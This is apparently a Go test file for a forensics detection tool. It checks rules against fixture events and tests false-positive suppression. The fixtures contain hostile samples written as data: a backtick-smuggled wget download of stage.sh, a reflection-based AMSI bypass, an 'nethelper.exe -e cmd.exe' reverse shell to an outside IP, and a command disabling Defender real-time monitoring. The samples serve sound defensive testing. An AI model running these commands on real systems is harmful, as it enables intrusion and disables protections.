package detect

import (
	"testing"
	"time"

	"tracefall/internal/model"
	"tracefall/internal/parsers/archivetriage"
)

func TestDFIRGapWave13_HTTPCommandInjection(t *testing.T) {
	ts := time.Date(2025, 4, 1, 10, 0, 0, 0, time.UTC)
	r := networkHTTPCommandInjectionRule{}

	evPos := model.Event{
		ID:            "e1",
		CaseID:        "c1",
		Timestamp:     ts,
		EventType:     model.EventWebRequest,
		ArtifactType:  model.ArtifactNetworkCapture,
		NetworkSource: "10.0.0.50",
		NetworkDest:   "10.0.0.1",
		Extra: map[string]string{
			"http_uri":          "/apply.cgi",
			"http_request_body": "config.admin_name=admin`wget+http://198.51.100.10:8000/stage.sh`",
		},
	}
	evBenign := model.Event{
		ID:            "e2",
		CaseID:        "c1",
		Timestamp:     ts.Add(time.Second),
		EventType:     model.EventWebRequest,
		ArtifactType:  model.ArtifactNetworkCapture,
		NetworkSource: "10.0.0.50",
		NetworkDest:   "10.0.0.1",
		Extra: map[string]string{
			"http_uri":          "/apply.cgi",
			"http_request_body": "action=save&username=admin&timezone=UTC",
		},
	}

	got := r.Evaluate([]model.Event{evPos, evBenign})
	if len(got) != 1 {
		t.Fatalf("got %d findings, want 1", len(got))
	}
	if got[0].Severity != model.SeverityHigh || got[0].RuleID != "network-http-command-injection" {
		t.Errorf("unexpected finding: %+v", got[0])
	}
}

func TestDFIRGapWave13_PowerShellAMSIBypass(t *testing.T) {
	ts := time.Date(2025, 4, 1, 11, 0, 0, 0, time.UTC)
	r := powershellAMSIBypassRule{}

	// Split multi-line obfuscated reflection AMSI bypass (no literal "amsi" word!).
	splitEvs := []model.Event{
		{ID: "p1", CaseID: "c1", Host: "WS01", User: "alice", Timestamp: ts, EventType: model.EventPowerShellHistoryCommand, CommandLine: `$a = [Ref].Assembly.GetTypes()`},
		{ID: "p2", CaseID: "c1", Host: "WS01", User: "alice", Timestamp: ts, EventType: model.EventPowerShellHistoryCommand, CommandLine: `ForEach($b in $a) {if ($b.Name -like "*iUtils") {$c = $b}}`},
		{ID: "p3", CaseID: "c1", Host: "WS01", User: "alice", Timestamp: ts, EventType: model.EventPowerShellHistoryCommand, CommandLine: `$d = $c.GetFields('NonPublic,Static')`},
		{ID: "p4", CaseID: "c1", Host: "WS01", User: "alice", Timestamp: ts, EventType: model.EventPowerShellHistoryCommand, CommandLine: `$f.SetValue($null,$true)`},
		{ID: "p5", CaseID: "c1", Host: "WS01", User: "bob", Timestamp: ts, EventType: model.EventPowerShellHistoryCommand, CommandLine: `Get-Service | Where-Object Status -eq Running`},
	}
	got := r.Evaluate(splitEvs)
	if len(got) != 1 {
		t.Fatalf("got %d findings for split AMSI bypass, want 1", len(got))
	}
	if got[0].Severity != model.SeverityHigh || len(got[0].SupportingEvents) != 4 {
		t.Errorf("unexpected split AMSI finding: %+v", got[0])
	}
}

func TestDFIRGapWave13_PackageSupplyChainHook(t *testing.T) {
	r := packageSupplyChainInstallHookRule{}
	ev := model.Event{
		ID:           "n1",
		CaseID:       "c1",
		EventType:    archivetriage.EventArchiveSuspiciousEntry,
		ArtifactType: archivetriage.ArtifactArchiveTriage,
		FilePath:     `C:\Users\dev\.nuget\packages\pkg\1.0.0\pkg.1.0.0.nupkg`,
		Extra: map[string]string{
			"package_ecosystem":           "nuget",
			"package_id":                  "Contoso.Helper",
			"package_version":             "1.0.0",
			"high_risk_reason":            "nuget_install_script_hook",
			"entry_name":                  "tools/init.ps1",
			"nuspec_authors":              "Official Maintainer",
			"nuget_repository_owners":     "rogue-account",
			"nuget_owner_author_mismatch": "true",
		},
	}
	got := r.Evaluate([]model.Event{ev})
	if len(got) != 1 || got[0].Severity != model.SeverityHigh {
		t.Fatalf("expected 1 high NuGet supply-chain finding, got %+v", got)
	}
}

func TestDFIRGapWave13_EmailPhishingLinkMassBccAndCloudCreds(t *testing.T) {
	ts := time.Date(2025, 4, 1, 12, 0, 0, 0, time.UTC)
	r := emailPhishingLinkOrMassDistributionRule{}
	evs := []model.Event{
		{
			ID: "m1", CaseID: "c1", Timestamp: ts, EventType: model.EventEmailMessage,
			ArtifactType: model.ArtifactOutlookMailbox, FilePath: "user.ost",
			Extra: map[string]string{
				"mail_from":          "phisher@external.example",
				"mail_to":            "staff@corp.example",
				"mail_subject":       "Invoice",
				"has_executable_url": "true",
				"executable_urls":    "http://198.51.100.7:9000/invoice.tiff.exe",
			},
		},
		{
			ID: "m2", CaseID: "c1", Timestamp: ts.Add(time.Minute), EventType: model.EventEmailMessage,
			ArtifactType: model.ArtifactOutlookMailbox, FilePath: "user.ost",
			Extra: map[string]string{
				"mail_from":           "staff@corp.example",
				"mail_subject":        "Invoice",
				"bcc_recipient_count": "42",
				"attachment_names":    "card.tiff",
			},
		},
		{
			ID: "m3", CaseID: "c1", Timestamp: ts.Add(2 * time.Minute), EventType: model.EventEmailMessage,
			ArtifactType: model.ArtifactOutlookMailbox, FilePath: "user.ost",
			Extra: map[string]string{
				"mail_subject":               "IAM keys",
				"cloud_credential_indicator": "true",
				"aws_access_key_ids":         "AKIAIOSFODNN7EXAMPLE",
			},
		},
		{
			ID: "m4", CaseID: "c1", Timestamp: ts.Add(3 * time.Minute), EventType: model.EventEmailMessage,
			ArtifactType: model.ArtifactOutlookMailbox, FilePath: "user.ost",
			Extra: map[string]string{
				"mail_from":    "colleague@corp.example",
				"mail_to":      "staff@corp.example",
				"mail_subject": "Lunch",
				"body_urls":    "https://intranet.corp.example/menu",
			},
		},
	}
	got := r.Evaluate(evs)
	if len(got) != 3 {
		t.Fatalf("got %d findings, want 3 (exec link + mass bcc + cloud creds)", len(got))
	}
}

func TestDFIRGapWave13_ScheduledTaskReverseShellAndDefenderTamper(t *testing.T) {
	ts := time.Date(2025, 4, 1, 13, 0, 0, 0, time.UTC)
	r := scheduledTaskReverseShellOrEvasionRule{}
	evs := []model.Event{
		{
			ID: "t1", CaseID: "c1", Host: "SRV01", Timestamp: ts, EventType: model.EventTaskCacheEntry,
			CommandLine: `C:\Windows\INF\nethelper.exe -e cmd.exe 198.51.100.22 2424`,
			Extra:       map[string]string{"task_name": `\NetHelperSync`},
		},
		{
			ID: "t2", CaseID: "c1", Host: "WS01", Timestamp: ts, EventType: model.EventScheduledTaskCreate,
			CommandLine: `PowerShell.exe Set-MpPreference -DisableRealtimeMonitoring $True`,
			Extra:       map[string]string{"task_name": `SystemDailyMaintenance`},
		},
		{
			ID: "t3", CaseID: "c1", Host: "WS01", Timestamp: ts, EventType: model.EventScheduledTaskCreate,
			CommandLine: `C:\ProgramData\Microsoft\Windows Defender\Platform\MpCmdRun.exe -IdleTask`,
			Extra:       map[string]string{"task_name": `WdVerification`},
		},
	}
	got := r.Evaluate(evs)
	if len(got) != 2 {
		t.Fatalf("got %d findings, want 2 (reverse shell + defender tamper)", len(got))
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh {
			t.Errorf("expected high severity for %+v", f)
		}
	}
}

func TestDFIRGapWave13_FPSuppressions(t *testing.T) {
	ts := time.Date(2025, 4, 1, 14, 0, 0, 0, time.UTC)

	// 1. Browser-loaded private-IP admin portal .js asset suppressed; CLI wget .sh kept.
	netRule := suspiciousHTTPPayloadCapture{}
	jsAsset := model.Event{
		ID: "h1", CaseID: "c1", Timestamp: ts, EventType: model.EventWebRequest, ArtifactType: model.ArtifactNetworkCapture,
		NetworkSource: "192.168.10.2", NetworkDest: "192.168.10.1", NetworkDestPort: 80,
		Extra: map[string]string{
			"status": "200", "reassembly": "complete", "http_host": "192.168.10.1",
			"uri": "/menu_all.js", "filename": "menu_all.js", "response_sha256": "aaa",
			"user_agent": "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0",
			"referrer":   "http://192.168.10.1/index.asp",
		},
	}
	shStage := model.Event{
		ID: "h2", CaseID: "c1", Timestamp: ts, EventType: model.EventWebRequest, ArtifactType: model.ArtifactNetworkCapture,
		NetworkSource: "192.168.10.1", NetworkDest: "198.51.100.99", NetworkDestPort: 8000,
		Extra: map[string]string{
			"status": "200", "reassembly": "complete", "http_host": "198.51.100.99:8000",
			"uri": "/stage.sh", "filename": "stage.sh", "response_sha256": "bbb",
			"user_agent": "Wget/1.21",
		},
	}
	gotNet := netRule.Evaluate([]model.Event{jsAsset, shStage})
	if len(gotNet) != 1 || gotNet[0].SupportingEvents[0] != "h2" {
		t.Fatalf("expected only stage.sh finding (menu_all.js suppressed), got %+v", gotNet)
	}

	// 2. cmd.exe -> kape.exe suppressed in suspicious-process-chain.
	chainRule := suspiciousProcessChain{}
	kapeEv := model.Event{
		ID: "c1", CaseID: "c1", Host: "WS01", Timestamp: ts, EventType: model.EventProcessCreate,
		ParentProcessName: "cmd.exe", ProcessName: "kape.exe", ProcessPath: `C:\temp\KAPE\kape.exe`,
		CommandLine: `C:\temp\KAPE\kape.exe --tsource C: --tdest C:\out`,
	}
	if fs := chainRule.Evaluate([]model.Event{kapeEv}); len(fs) != 0 {
		t.Fatalf("expected cmd.exe -> kape.exe suppressed, got %+v", fs)
	}

	// 3. HOST$ -> DWM-1 / UMFD-1 suppressed in explicit-credential-use.
	expRule := explicitCredentialUse{}
	dwmEv := model.Event{
		ID: "x1", CaseID: "c1", Host: "WS01", Timestamp: ts, EventType: model.EventLogonExplicitCreds,
		User: "WS01$", Extra: map[string]string{"target_user_name": "DWM-1"},
	}
	realExpEv := model.Event{
		ID: "x2", CaseID: "c1", Host: "WS01", Timestamp: ts, EventType: model.EventLogonExplicitCreds,
		User: "alice", Extra: map[string]string{"target_user_name": "domainadmin"},
	}
	if fs := expRule.Evaluate([]model.Event{dwmEv, realExpEv}); len(fs) != 1 || fs[0].SupportingEvents[0] != "x2" {
		t.Fatalf("expected only real explicit cred use (DWM-1 suppressed), got %+v", fs)
	}

	// 4. Stock MicrosoftEdgeAutoLaunch_* suppressed in new-registry-run-key.
	runRule := newRegistryRunKey{}
	edgeRun := model.Event{
		ID: "r1", CaseID: "c1", Host: "WS01", Timestamp: ts, EventType: model.EventRegistryRunKey,
		RegistryPath: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\MicrosoftEdgeAutoLaunch_ABCDEF1234`,
		Extra: map[string]string{
			"value_name": "MicrosoftEdgeAutoLaunch_ABCDEF1234",
			"value_data": `"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --no-startup-window`,
		},
	}
	if fs := runRule.Evaluate([]model.Event{edgeRun}); len(fs) != 0 {
		t.Fatalf("expected MicrosoftEdgeAutoLaunch Run key suppressed, got %+v", fs)
	}
}

func TestDFIRGapWave13_CatalogCoverage(t *testing.T) {
	for _, r := range dfirGapWave13Rules() {
		if _, ok := DocFor(r.ID()); !ok {
			t.Errorf("Wave 13 rule %q missing from catalog.go", r.ID())
		}
	}
}
